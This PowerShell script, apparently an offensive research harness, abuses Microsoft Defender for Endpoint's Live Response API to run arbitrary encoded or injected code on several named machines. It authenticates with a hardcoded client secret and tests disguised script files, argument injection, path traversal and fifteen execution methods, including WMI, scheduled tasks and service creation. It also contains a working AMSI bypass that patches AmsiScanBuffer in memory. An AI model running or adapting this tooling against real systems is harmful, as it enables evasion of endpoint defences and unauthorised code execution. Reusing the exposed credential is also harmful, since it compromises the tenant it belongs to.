$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# ============================================================
# ITER15: CONSOLIDATED MEGA STRESS TEST
# ALL methods × ALL delivery mechanisms × ALL parameter combos
# SenseIR injection (NtCreateThreadEx) + Breakaway persistence
# ============================================================
Write-Output "=== ITER15 CONSOLIDATED MEGA STRESS TEST ==="
Write-Output "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

$tenantId = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$script:tokenAcquiredAt = $null
$script:headers = $null

function Refresh-Token {
    $body = @{
        grant_type    = 'client_credentials'
        client_id     = $appId
        client_secret = $secret
        scope         = 'https://api.securitycenter.microsoft.com/.default'
    }
    $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $body
    $script:headers = @{ Authorization = "Bearer $($tok.access_token)" }
    $script:tokenAcquiredAt = Get-Date
    Write-Output "TOKEN_REFRESH: $(Get-Date -Format 'HH:mm:ss') (valid ~65min)"
}

function Ensure-Token {
    if (-not $script:tokenAcquiredAt -or ((Get-Date) - $script:tokenAcquiredAt).TotalMinutes -gt 50) {
        Refresh-Token
    }
}

Refresh-Token

$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
$machineNames = @{ $ws2 = 'ws2'; $ws4 = 'ws4'; $fs1 = 'fs1' }
$results = @{}

# ============================================================
# ROBUST Helper Functions
# ============================================================
function Force-CleanSession($machineId) {
    Ensure-Token
    $machineName = $machineNames[$machineId]
    for ($i = 1; $i -le 3; $i++) {
        try {
            # List ALL recent actions (no OData filter -avoids 400 errors)
            $allActs = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions?`$top=50" -Headers $script:headers -Method GET
            $active = $allActs.value | Where-Object { $_.machineId -eq $machineId -and $_.status -in @('InProgress','Pending') }
            if ($active.Count -eq 0) {
                Write-Output "  CleanSession($machineName): No active sessions"
                return
            }
            Write-Output "  CleanSession($machineName): Found $($active.Count) active, cancelling..."
            foreach ($a in $active) {
                try {
                    Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($a.id)/cancel" `
                        -Headers $script:headers -Method POST -Body '{"Comment":"i15_clean"}' -ContentType 'application/json' | Out-Null
                    Write-Output "    Cancelled: $($a.id)"
                } catch { Write-Output "    Cancel failed: $($a.id) -$($_.Exception.Message)" }
            }
            Start-Sleep -Seconds 15
        } catch { Write-Output "  CleanSession($machineName): Error -$($_.Exception.Message)" }
    }
    Start-Sleep -Seconds 10
}

function Submit-LR($machineId, $scriptName, $args_val, $comment, $timeoutSec) {
    Ensure-Token
    $commentVal = if ($comment) { $comment } else { "iter15" }
    $waitMax = if ($timeoutSec) { $timeoutSec } else { 180 }
    $cmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = $scriptName }) }
    if ($args_val) { $cmd.params += @{ key = 'Args'; value = $args_val } }
    $body = @{ Commands = @($cmd); Comment = $commentVal }
    $jsonBody = $body | ConvertTo-Json -Depth 5
    for ($attempt = 1; $attempt -le 5; $attempt++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
                -Headers $script:headers -Method POST -Body $jsonBody -ContentType 'application/json'
            return @{ Success = $true; Response = $resp; Error = $null }
        } catch {
            $errBody = ""
            try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
            if ($errBody -match 'ActiveRequestAlreadyExists') {
                Force-CleanSession $machineId
                Start-Sleep -Seconds ([math]::Pow(2, $attempt) * 10)
            } elseif ($errBody -match '429') {
                Start-Sleep -Seconds ([math]::Pow(2, $attempt) * 15)
            } elseif ($errBody -match 'Unauthorized' -or $_.Exception.Message -match '401') {
                $script:tokenAcquiredAt = $null; Ensure-Token
            } else {
                return @{ Success = $false; Response = $null; Error = "$($_.Exception.Message) BODY=$errBody" }
            }
        }
    }
    return @{ Success = $false; Response = $null; Error = "MAX_RETRIES_EXHAUSTED" }
}

function Wait-LRResult($actionId, $timeoutSec) {
    $deadline = (Get-Date).AddSeconds($timeoutSec)
    while ((Get-Date) -lt $deadline) {
        Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $script:headers -Method GET
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { return @{ status = $st.status; id = $actionId } }
        } catch {
            if ($_.Exception.Message -match '401') { $script:tokenAcquiredAt = $null; Ensure-Token }
        }
        Start-Sleep -Seconds 8
    }
    return @{ status = 'TIMEOUT'; id = $actionId }
}

function Get-LROutput($actionId) {
    Ensure-Token
    try {
        $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=0)" `
            -Headers $script:headers -Method GET
        $raw = Invoke-RestMethod -Uri $dl.value -Method GET
        $out = if ($raw.PSObject.Properties['script_output']) { $raw.script_output } else { $raw | Out-String }
        return $out -replace '\x00',''
    } catch { return "GET_OUTPUT_FAIL: $($_.Exception.Message)" }
}

function Run-Test($testName, $machineId, $scriptName, $args_val, $timeoutSec) {
    Ensure-Token
    $wait = if ($timeoutSec) { $timeoutSec } else { 180 }
    Write-Output "[$testName] Starting on $($machineNames[$machineId])..."
    $sub = Submit-LR -machineId $machineId -scriptName $scriptName -args_val $args_val -comment "i15_$testName" -timeoutSec $wait
    if (-not $sub.Success) {
        $results[$testName] = @{ Status = 'SUBMIT_FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $sub.Error }
        Write-Output "[$testName] SUBMIT_FAIL: $($sub.Error)"
        return
    }
    $actionId = $sub.Response.id
    Write-Output "[$testName] ActionId=$actionId -- waiting (max ${wait}s)..."
    $final = Wait-LRResult -actionId $actionId -timeoutSec $wait
    $output = Get-LROutput -actionId $actionId
    $results[$testName] = @{ Status = $final.status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
    Write-Output "[$testName] $($final.status) at $(Get-Date -Format 'HH:mm:ss')"
}

function Run-AH($testName, $kql) {
    Ensure-Token
    Write-Output "[$testName] Running AH query..."
    try {
        $body = @{ Query = $kql } | ConvertTo-Json
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" `
            -Headers $script:headers -Method POST -Body $body -ContentType 'application/json'
        $rows = if ($resp.Results) { $resp.Results.Count } else { 0 }
        $output = "Rows=$rows`n"
        foreach ($row in ($resp.Results | Select-Object -First 15)) { $output += "  $($row | ConvertTo-Json -Compress)`n" }
        $results[$testName] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
        Write-Output "[$testName] Rows=$rows"
    } catch {
        if ($_.Exception.Message -match '401') { $script:tokenAcquiredAt = $null; Ensure-Token
            try {
                $body = @{ Query = $kql } | ConvertTo-Json
                $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" `
                    -Headers $script:headers -Method POST -Body $body -ContentType 'application/json'
                $rows = if ($resp.Results) { $resp.Results.Count } else { 0 }
                $output = "Rows=$rows`n"
                foreach ($row in ($resp.Results | Select-Object -First 15)) { $output += "  $($row | ConvertTo-Json -Compress)`n" }
                $results[$testName] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
                Write-Output "[$testName] Rows=$rows (retry)"
                return
            } catch {}
        }
        $results[$testName] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
        Write-Output "[$testName] FAIL: $($_.Exception.Message)"
    }
}

function Submit-MultiCmd($testName, $machineId, $commands, $comment) {
    Ensure-Token
    Write-Output "[$testName] Sending multi-command API call..."
    $body = @{ Commands = $commands; Comment = $comment } | ConvertTo-Json -Depth 5
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
            -Headers $script:headers -Method POST -Body $body -ContentType 'application/json'
        $actionId = $resp.id
        Write-Output "[$testName] ActionId=$actionId -- waiting..."
        $final = Wait-LRResult -actionId $actionId -timeoutSec 240
        $output = Get-LROutput -actionId $actionId
        $results[$testName] = @{ Status = $final.status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
        Write-Output "[$testName] $($final.status)"
    } catch {
        $errBody = ""
        try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
        $results[$testName] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $errBody }
        Write-Output "[$testName] FAIL: $errBody"
    }
}

function Encode-B64($code) {
    [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($code))
}

# ============================================================
# PHASE 0: CLEANUP -Force clean all machines
# ============================================================
Write-Output "`n=== PHASE 0: CLEANUP ==="
Force-CleanSession $ws2
Force-CleanSession $ws4
Force-CleanSession $fs1
Start-Sleep -Seconds 15
Write-Output "PHASE 0 COMPLETE`n"

# ============================================================
# PHASE 1: DELIVERY MECHANISM MATRIX (11 tests)
# Same payload (whoami+hostname+pid) delivered via EVERY mechanism
# ============================================================
Write-Output "=== PHASE 1: DELIVERY MECHANISM MATRIX ==="

$basePayload = 'Write-Output "DELIVERY_TEST HOST=$(hostname) USER=$(whoami) PID=$PID EXEC=OK"'

# 1A: B64 via st3_b64exec.ps1
$b64 = Encode-B64 $basePayload
Run-Test "P1_A_B64_EXEC" $ws2 "st3_b64exec.ps1" $b64
Start-Sleep -Seconds 15

# 1B: Args injection via st3_argsforbidden.ps1
Run-Test "P1_B_ARGS_FORBIDDEN" $ws2 "st3_argsforbidden.ps1" $basePayload
Start-Sleep -Seconds 15

# 1C: .py extension (disguised PS)
Run-Test "P1_C_PY_EXTENSION" $ws2 "disguised_ps_test.py" (Encode-B64 $basePayload)
Start-Sleep -Seconds 15

# 1D: .txt extension (disguised PS)
Run-Test "P1_D_TXT_EXTENSION" $ws2 "disguised_ps_test.txt" "DELIVERY_TXT_TEST"
Start-Sleep -Seconds 15

# 1E: Random library script (combos_hello.ps1)
Run-Test "P1_E_RANDOM_SCRIPT" $ws2 "combos_hello.ps1" "HELLO_I15"
Start-Sleep -Seconds 15

# 1F: Long-filename script (AAAA...ps1)
$longName = "A" * 238 + ".ps1"
Run-Test "P1_F_LONGNAME_SCRIPT" $ws2 $longName "LONGNAME_TEST"
Start-Sleep -Seconds 15

# 1G: B64 exec on ws4 (Win11)
Run-Test "P1_G_B64_WS4" $ws4 "st3_b64exec.ps1" (Encode-B64 $basePayload)
Start-Sleep -Seconds 15

# 1H: B64 exec on fs1 (Server2022)
Run-Test "P1_H_B64_FS1" $fs1 "st3_b64exec.ps1" (Encode-B64 $basePayload)
Start-Sleep -Seconds 15

# 1I: Multi-command (2x RunScript in single API call)
$cmds = @(
    @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' }, @{ key = 'Args'; value = (Encode-B64 'Write-Output "MULTI_CMD_1 PID=$PID"') }) },
    @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_argsforbidden.ps1' }, @{ key = 'Args'; value = 'Write-Output "MULTI_CMD_2 PID=$PID"' }) }
)
Submit-MultiCmd "P1_I_MULTI_CMD" $ws2 $cmds "i15_multicmd"
Start-Sleep -Seconds 15

# 1J: PutFile + RunScript chain
$cmds2 = @(
    @{ type = 'PutFile'; params = @(@{ key = 'FileName'; value = 'iter3_test.json' }) },
    @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' }, @{ key = 'Args'; value = (Encode-B64 'Write-Output "PUTFILE_CHAIN PID=$PID"; if (Test-Path "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\iter3_test.json") { Write-Output "FILE_DELIVERED=TRUE" } else { Write-Output "FILE_NOT_FOUND" }') }) }
)
Submit-MultiCmd "P1_J_PUTFILE_CHAIN" $ws2 $cmds2 "i15_putfile"
Start-Sleep -Seconds 15

# 1K: Direct script execution (no wrapper, named script with benign Args)
Run-Test "P1_K_DIRECT_SCRIPT" $ws2 "iter10_empty.ps1" "DIRECT_EXEC_TEST"
Start-Sleep -Seconds 15

Write-Output "`nPHASE 1 COMPLETE: $(Get-Date -Format 'HH:mm:ss')`n"

# ============================================================
# PHASE 2: EXECUTION METHOD MATRIX (10 tests)
# ALL 15 execution methods via B64, proving each works
# ============================================================
Write-Output "=== PHASE 2: EXECUTION METHOD MATRIX ==="

# 2A: M1 DirectPS + M2 ScriptBlock + M3 IEX (combined to save time)
$exec_methods_a = Encode-B64 @'
$out = "=== EXEC_METHODS_A ===`n"
# M1: Direct
$out += "M1_DIRECT: $(whoami) PID=$PID`n"
# M2: ScriptBlock::Create
$sb = [ScriptBlock]::Create('Write-Output "M2_SB: $(hostname)"'); $m2 = & $sb
$out += "$m2`n"
# M3: IEX
$m3 = IEX 'Write-Output "M3_IEX: $env:COMPUTERNAME"'
$out += "$m3`n"
Write-Output $out
'@
Run-Test "P2_A_M1_M2_M3" $ws2 "st3_b64exec.ps1" $exec_methods_a
Start-Sleep -Seconds 15

# 2B: M4 cmd.exe + M5 Nested PS + M9 EncodedCommand
$exec_methods_b = Encode-B64 @'
$out = "=== EXEC_METHODS_B ===`n"
# M4: cmd.exe
$m4 = cmd.exe /c "echo M4_CMD:%COMPUTERNAME%:%USERNAME%"
$out += "M4: $m4`n"
# M5: Nested PowerShell
$m5 = powershell.exe -NoP -C "Write-Output 'M5_NESTED:OK'"
$out += "M5: $m5`n"
# M9: EncodedCommand (double-B64!)
$inner = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "M9_ENCODED:OK"'))
$m9 = powershell.exe -NoP -EncodedCommand $inner
$out += "M9: $m9`n"
Write-Output $out
'@
Run-Test "P2_B_M4_M5_M9" $ws2 "st3_b64exec.ps1" $exec_methods_b
Start-Sleep -Seconds 15

# 2C: M6 Process::Start + M7 WMI + M8 Start-Process
$exec_methods_c = Encode-B64 @'
$out = "=== EXEC_METHODS_C ===`n"
# M6: .NET Process::Start
$p6 = New-Object System.Diagnostics.Process
$p6.StartInfo.FileName = "cmd.exe"; $p6.StartInfo.Arguments = "/c echo M6_DOTNET_OK"
$p6.StartInfo.RedirectStandardOutput = $true; $p6.StartInfo.UseShellExecute = $false
$p6.Start() | Out-Null; $m6 = $p6.StandardOutput.ReadToEnd(); $p6.WaitForExit()
$out += "M6: $($m6.Trim())`n"
# M7: WMI Create
$tmpWmi = "C:\Temp\i15_wmi.txt"
([wmiclass]"Win32_Process").Create("cmd /c echo M7_WMI_OK > $tmpWmi") | Out-Null
Start-Sleep -Seconds 2
if (Test-Path $tmpWmi) { $out += "M7: $(Get-Content $tmpWmi)`n"; Remove-Item $tmpWmi -Force } else { $out += "M7: FILE_NOT_FOUND`n" }
# M8: Start-Process
$tmpSp = "C:\Temp\i15_sp.txt"
Start-Process cmd.exe -ArgumentList "/c echo M8_START_PROC_OK > $tmpSp" -Wait -NoNewWindow
if (Test-Path $tmpSp) { $out += "M8: $(Get-Content $tmpSp)`n"; Remove-Item $tmpSp -Force } else { $out += "M8: FILE_NOT_FOUND`n" }
Write-Output $out
'@
Run-Test "P2_C_M6_M7_M8" $ws2 "st3_b64exec.ps1" $exec_methods_c
Start-Sleep -Seconds 15

# 2D: M10 Reflection + M11 File-exec + M12 Dot-source
$exec_methods_d = Encode-B64 @'
$out = "=== EXEC_METHODS_D ===`n"
# AMSI bypass first
try {
    $w = Add-Type -MemberDefinition '[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);' -Name "K15D" -Namespace "W15D" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)
    $out += "AMSI=PATCHED`n"
} catch { $out += "AMSI_FAIL: $_`n" }
# M10: Reflection -compile C# in-memory
try {
    $asm = Add-Type -TypeDefinition 'using System; using System.Runtime.InteropServices; public class R15 { [DllImport("kernel32.dll")] public static extern uint GetCurrentProcessId(); public static string Run() { return string.Format("M10_REFL PID={0}", GetCurrentProcessId()); } }' -PassThru
    $out += "M10: $([R15]::Run())`n"
} catch { $out += "M10_FAIL: $_`n" }
# M11: File write + dot-source
$tmpPs = "C:\Temp\i15_m11.ps1"
Set-Content -Path $tmpPs -Value 'Write-Output "M11_FILE_EXEC:OK"'
$m11 = . $tmpPs; $out += "M11: $m11`n"
Remove-Item $tmpPs -Force
# M12: Dot-source inline
$m12 = . ([ScriptBlock]::Create('Write-Output "M12_DOTSOURCE:OK"'))
$out += "M12: $m12`n"
Write-Output $out
'@
Run-Test "P2_D_M10_M11_M12" $ws2 "st3_b64exec.ps1" $exec_methods_d 240
Start-Sleep -Seconds 15

# 2E: M13 WScript.Shell + M14 SchTask + M15 Service
$exec_methods_e = Encode-B64 @'
$out = "=== EXEC_METHODS_E ===`n"
# M13: WScript.Shell.Exec with stdout capture
try {
    $ws = New-Object -ComObject WScript.Shell
    $ex = $ws.Exec("cmd /c whoami")
    $wsOut = ""; do { Start-Sleep -Milliseconds 100 } while ($ex.Status -eq 0)
    if (-not $ex.StdOut.AtEndOfStream) { $wsOut = $ex.StdOut.ReadAll().Trim() }
    $out += "M13_WSCRIPT: $wsOut EXIT=$($ex.ExitCode)`n"
} catch { $out += "M13_FAIL: $_`n" }
# M14: Scheduled Task
$tmpSt = "C:\Temp\i15_st.txt"
schtasks /create /tn "i15test" /tr "cmd /c echo M14_SCHTASK_OK > $tmpSt" /sc once /st 00:00 /f 2>$null
schtasks /run /tn "i15test" 2>$null; Start-Sleep -Seconds 3
if (Test-Path $tmpSt) { $out += "M14: $(Get-Content $tmpSt)`n"; Remove-Item $tmpSt -Force } else { $out += "M14: FILE_NOT_FOUND`n" }
schtasks /delete /tn "i15test" /f 2>$null
# M15: Service creation
$tmpSvc = "C:\Temp\i15_svc.txt"
sc.exe create i15svc binPath= "cmd /c echo M15_SVC_OK > $tmpSvc" type= own start= demand 2>$null
sc.exe start i15svc 2>$null; Start-Sleep -Seconds 3
if (Test-Path $tmpSvc) { $out += "M15: $(Get-Content $tmpSvc)`n"; Remove-Item $tmpSvc -Force } else { $out += "M15: SVC_NO_FILE`n" }
sc.exe delete i15svc 2>$null
Write-Output $out
'@
Run-Test "P2_E_M13_M14_M15" $ws2 "st3_b64exec.ps1" $exec_methods_e 240
Start-Sleep -Seconds 15

Write-Output "`nPHASE 2 COMPLETE: $(Get-Date -Format 'HH:mm:ss')`n"

# ============================================================
# PHASE 3: ARGS STRESS TEST (8 tests)
# ALL parameter combos, forbidden chars, edge cases
# ============================================================
Write-Output "=== PHASE 3: ARGS STRESS TEST ==="

# 3A: Unicode in Args
Run-Test "P3_A_UNICODE" $ws2 "st3_argsforbidden.ps1" 'Write-Output "UNICODE: AE=`u{00C6} OMEGA=`u{03A9} SIGMA=`u{03A3} SNOWMAN=`u{2603} OK"'
Start-Sleep -Seconds 15

# 3B: Backtick escapes in Args
Run-Test "P3_B_BACKTICK" $ws2 "st3_argsforbidden.ps1" 'Write-Output "TAB:`tNL:`nCR:`rNULL_SKIP OK"'
Start-Sleep -Seconds 15

# 3C: Multi-statement semicolons
Run-Test "P3_C_MULTI_STMT" $ws2 "st3_argsforbidden.ps1" '$a=1; $b=2; $c=$a+$b; Write-Output "SUM=$c TRIPLE=$($c*3) HOST=$(hostname)"'
Start-Sleep -Seconds 15

# 3D: Special PS variables
Run-Test "P3_D_SPECIAL_VARS" $ws2 "st3_argsforbidden.ps1" 'Write-Output "PID=$PID HOST=$($env:COMPUTERNAME) VER=$($PSVersionTable.PSVersion) ARCH=$([IntPtr]::Size*8)bit"'
Start-Sleep -Seconds 15

# 3E: Complex data structures (hashtable + array + pipeline)
Run-Test "P3_E_COMPLEX_DATA" $ws2 "st3_argsforbidden.ps1" '$h=@{}; $h["k1"]="v1"; $h["k2"]="v2"; @(1,2,3) | % { $h["i$_"]=$_ }; $h.GetEnumerator() | Sort-Object Name | % { Write-Output "$($_.Key)=$($_.Value)" }'
Start-Sleep -Seconds 15

# 3F: Pipe chains
Run-Test "P3_F_PIPES" $ws2 "st3_argsforbidden.ps1" 'Get-Process | Sort-Object WS -Descending | Select-Object -First 5 | Format-Table Name,Id,@{N="WS_MB";E={[math]::Round($_.WS/1MB,1)}} -AutoSize | Out-String'
Start-Sleep -Seconds 15

# 3G: Nested subexpressions
Run-Test "P3_G_NESTED_SUBEXPR" $ws2 "st3_argsforbidden.ps1" '$x="PROOF"; Write-Output "VAR=$x PID=$PID HOST=$(hostname) DATE=$((Get-Date).ToString(''HH:mm:ss'')) PROCS=$((Get-Process).Count)"'
Start-Sleep -Seconds 15

# 3H: Max complexity -combine EVERYTHING
$maxArgs = Encode-B64 @'
$out = "=== MAX_COMPLEXITY ===`n"
# All proven chars in one payload
$h = @{}; $h['k'] = 'v'
@(1,2,3) | % { $h["i$_"] = $_ }
$procs = Get-Process | Select -First 3
$out += "HASH_COUNT=$($h.Count)`n"
$out += "PROCS=$($procs.Count)`n"
$sb = [ScriptBlock]::Create('Write-Output "SB_IN_MAX"')
$m = & $sb
$out += "SB=$m`n"
$out += "PID=$PID HOST=$(hostname) USER=$(whoami)`n"
$out += "ARCH=$([IntPtr]::Size*8)bit PS=$($PSVersionTable.PSVersion)`n"
$out += "ENV_COUNT=$((Get-ChildItem env:).Count)`n"
$out += "MAX_COMPLEXITY=PASS`n"
Write-Output $out
'@
Run-Test "P3_H_MAX_COMPLEXITY" $ws2 "st3_b64exec.ps1" $maxArgs
Start-Sleep -Seconds 15

Write-Output "`nPHASE 3 COMPLETE: $(Get-Date -Format 'HH:mm:ss')`n"

# ============================================================
# PHASE 3B: DIRECT-EXEC VIA ARGSFORBIDDEN -ALL METHODS (8 tests)
# Execute ALL 15 methods through st3_argsforbidden.ps1 (raw Args, no B64)
# ============================================================
Write-Output "=== PHASE 3B: DIRECT-EXEC ALL METHODS VIA ARGS ==="

# 3B1: M1+M2+M3 via Args (Direct + ScriptBlock + IEX)
Run-Test "P3B_1_M1M2M3_ARGS" $ws2 "st3_argsforbidden.ps1" '$m1=whoami; $sb=[ScriptBlock]::Create("hostname"); $m2=& $sb; $m3=IEX ''Write-Output "IEX_OK"''; Write-Output "M1=$m1 M2=$m2 M3=$m3"'
Start-Sleep -Seconds 15

# 3B2: M4 cmd.exe via Args
Run-Test "P3B_2_M4_CMD_ARGS" $ws2 "st3_argsforbidden.ps1" '$r=cmd.exe /c "echo CMD_ARGS_OK:%COMPUTERNAME%"; Write-Output "M4=$r"'
Start-Sleep -Seconds 15

# 3B3: M5 Nested PS via Args
Run-Test "P3B_3_M5_NESTED_ARGS" $ws2 "st3_argsforbidden.ps1" '$r=powershell.exe -NoP -C "Write-Output NESTED_ARGS_OK"; Write-Output "M5=$r"'
Start-Sleep -Seconds 15

# 3B4: M6 Process::Start via Args
Run-Test "P3B_4_M6_PROCESS_ARGS" $ws2 "st3_argsforbidden.ps1" '$p=New-Object System.Diagnostics.Process; $p.StartInfo.FileName="cmd.exe"; $p.StartInfo.Arguments="/c echo PROC_ARGS_OK"; $p.StartInfo.RedirectStandardOutput=$true; $p.StartInfo.UseShellExecute=$false; $p.Start()|Out-Null; $r=$p.StandardOutput.ReadToEnd(); $p.WaitForExit(); Write-Output "M6=$($r.Trim())"'
Start-Sleep -Seconds 15

# 3B5: M9 EncodedCommand via Args (double encoding -Args wraps EncodedCommand)
Run-Test "P3B_5_M9_ENCODED_ARGS" $ws2 "st3_argsforbidden.ps1" '$ec=[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes("Write-Output ENC_ARGS_OK")); $r=powershell.exe -NoP -EncodedCommand $ec; Write-Output "M9=$r"'
Start-Sleep -Seconds 15

# 3B6: M11 File write+exec via Args
Run-Test "P3B_6_M11_FILE_ARGS" $ws2 "st3_argsforbidden.ps1" 'Set-Content -Path "C:\Temp\i15_args.ps1" -Value ''Write-Output "FILE_ARGS_OK"''; $r=. "C:\Temp\i15_args.ps1"; Remove-Item "C:\Temp\i15_args.ps1" -Force; Write-Output "M11=$r"'
Start-Sleep -Seconds 15

# 3B7: M12 Dot-source inline via Args
Run-Test "P3B_7_M12_DOTSRC_ARGS" $ws2 "st3_argsforbidden.ps1" '$r=. ([ScriptBlock]::Create("Write-Output DOTSRC_ARGS_OK")); Write-Output "M12=$r"'
Start-Sleep -Seconds 15

# 3B8: Complex pipeline via Args (M1 + pipes + formatting)
Run-Test "P3B_8_PIPELINE_ARGS" $ws2 "st3_argsforbidden.ps1" 'Get-Process | Sort-Object WS -Desc | Select -First 3 | % { Write-Output "PROC: $($_.Name) PID=$($_.Id) WS=$([math]::Round($_.WS/1MB,1))MB" }'
Start-Sleep -Seconds 15

Write-Output "`nPHASE 3B COMPLETE: $(Get-Date -Format 'HH:mm:ss')`n"

# ============================================================
# PHASE 3C: SCRIPTLESS API TESTS (6 tests)
# What happens with no script, empty script, wrong type, etc.
# ============================================================
Write-Output "=== PHASE 3C: SCRIPTLESS API TESTS ==="

function Submit-Raw-API($testName, $machineId, $jsonBody) {
    Ensure-Token
    Write-Output "[$testName] Sending raw API call..."
    try {
        $resp = Invoke-WebRequest -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
            -Headers $script:headers -Method POST -Body $jsonBody -ContentType 'application/json' -UseBasicParsing
        $results[$testName] = @{ Status = "HTTP_$($resp.StatusCode)"; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $resp.Content.Substring(0, [Math]::Min(500, $resp.Content.Length)) }
        Write-Output "[$testName] HTTP $($resp.StatusCode)"
        try { $parsed = $resp.Content | ConvertFrom-Json; if ($parsed.id) { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($parsed.id)/cancel" -Headers $script:headers -Method POST -Body '{"Comment":"i15_cancel"}' -ContentType 'application/json' | Out-Null } } catch {}
    } catch {
        $errBody = ""
        try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
        $statusCode = 0
        try { $statusCode = [int]$_.Exception.Response.StatusCode } catch {}
        $results[$testName] = @{ Status = "HTTP_$statusCode"; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = "$errBody" }
        Write-Output "[$testName] HTTP $statusCode -- $($errBody.Substring(0, [Math]::Min(200, $errBody.Length)))"
    }
}

# 3C1: Empty ScriptName
$body1 = @{ Commands = @(@{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = '' }) }); Comment = 'i15_empty_script' } | ConvertTo-Json -Depth 5
Submit-Raw-API "P3C_1_EMPTY_NAME" $ws2 $body1
Start-Sleep -Seconds 5

# 3C2: No ScriptName param at all
$body2 = @{ Commands = @(@{ type = 'RunScript'; params = @() }); Comment = 'i15_no_scriptname' } | ConvertTo-Json -Depth 5
Submit-Raw-API "P3C_2_NO_SCRIPTNAME" $ws2 $body2
Start-Sleep -Seconds 5

# 3C3: Nonexistent script
$body3 = @{ Commands = @(@{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'doesnotexist_xyz.ps1' }) }); Comment = 'i15_nonexist' } | ConvertTo-Json -Depth 5
Submit-Raw-API "P3C_3_NONEXIST" $ws2 $body3
Start-Sleep -Seconds 5

# 3C4: Unknown command type
$body4 = @{ Commands = @(@{ type = 'Execute'; params = @(@{ key = 'Command'; value = 'whoami' }) }); Comment = 'i15_unknown_type' } | ConvertTo-Json -Depth 5
Submit-Raw-API "P3C_4_UNKNOWN_TYPE" $ws2 $body4
Start-Sleep -Seconds 5

# 3C5: Path traversal in ScriptName
$body5 = @{ Commands = @(@{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = '..\..\..\..\Windows\System32\calc.exe' }) }); Comment = 'i15_traversal' } | ConvertTo-Json -Depth 5
Submit-Raw-API "P3C_5_TRAVERSAL" $ws2 $body5
Start-Sleep -Seconds 5

# 3C6: InlineCode injection attempt
$body6 = @{ Commands = @(@{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' }, @{ key = 'Args'; value = 'test' }, @{ key = 'InlineCode'; value = 'whoami' }) }); Comment = 'i15_inline' } | ConvertTo-Json -Depth 5
Submit-Raw-API "P3C_6_INLINE_CODE" $ws2 $body6
Start-Sleep -Seconds 5

# Clean up any stale sessions from raw API calls
Force-CleanSession $ws2
Start-Sleep -Seconds 15

Write-Output "`nPHASE 3C COMPLETE: $(Get-Date -Format 'HH:mm:ss')`n"

# ============================================================
# PHASE 3D: RANDOM LIBRARY SCRIPT STRESS (4 tests)
# Execute using random scripts from the 158-file library
# ============================================================
